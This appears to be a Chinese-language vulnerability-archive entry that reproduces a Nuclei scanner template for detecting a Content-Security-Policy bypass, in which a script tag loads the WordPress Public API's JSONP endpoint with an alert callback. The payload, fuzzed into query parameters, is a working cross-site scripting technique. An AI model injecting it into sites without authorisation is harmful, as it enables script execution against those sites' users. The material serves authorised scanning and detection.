---
title: 'wordpress-public-api-csp-bypass: Content-Security-Policy Bypass - WordPress Public API'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Public API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/wordpress-public-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/mM5p9P4hJt2QOr0YtSZQeb2LKmxoTjt9ltFo7q6BaK6z-mxphLo_ZYg-qtKAJQWUm8RSsmHAaqlMuV7riUrX2BuwuEMc0fsupPoZHkAQB4EM2qhshBxUSoqBPnYvXGJhdrWieg
references:
- https://pwn.ai/blog/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution
- https://octagon.net/blog/2022/05/29/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution/
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://nuclei-templates.com/vulnerability/dast/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/bug-bytes/bug-bytes-172-pre-hijacking-accounts-csp-bypass-using-wordpress-unusual-ssrf-phishing-chain
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
---

# wordpress-public-api-csp-bypass: Content-Security-Policy Bypass - WordPress Public API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mM5p9P4hJt2QOr0YtSZQeb2LKmxoTjt9ltFo7q6BaK6z-mxphLo_ZYg-qtKAJQWUm8RSsmHAaqlMuV7riUrX2BuwuEMc0fsupPoZHkAQB4EM2qhshBxUSoqBPnYvXGJhdrWieg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Public API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: wordpress-public-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - WordPress Public API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,wordpress-public-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "wordpress.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: wordpress_public_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://public-api.wordpress.com/rest/v1/sites/en.blog.wordpress.com/posts/?number=1&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "wordpress_public_api_csp_xss == true"
# digest: 4a0a0047304502207bbfcb212a4b1b38611e5a3a11128719649ffe3d8428f3f75a2089e0c1aade8e022100ab0c7c78300d7ed1a1e0fc0be2afdf9a3a16330fcc549092b10e84d223b572f9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-public-api-csp-bypass-content-security-policy-bypass-wordpress-public-api.yaml`](../../pocs/2025/2025_wordpress-public-api-csp-bypass-content-security-policy-bypass-wordpress-public-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/wordpress-public-api-csp-bypass.yaml
- https://pwn.ai/blog/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution
- https://octagon.net/blog/2022/05/29/bypass-csp-using-wordpress-by-abusing-same-origin-method-execution/
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://nuclei-templates.com/vulnerability/dast/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/bug-bytes/bug-bytes-172-pre-hijacking-accounts-csp-bypass-using-wordpress-unusual-ssrf-phishing-chain
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
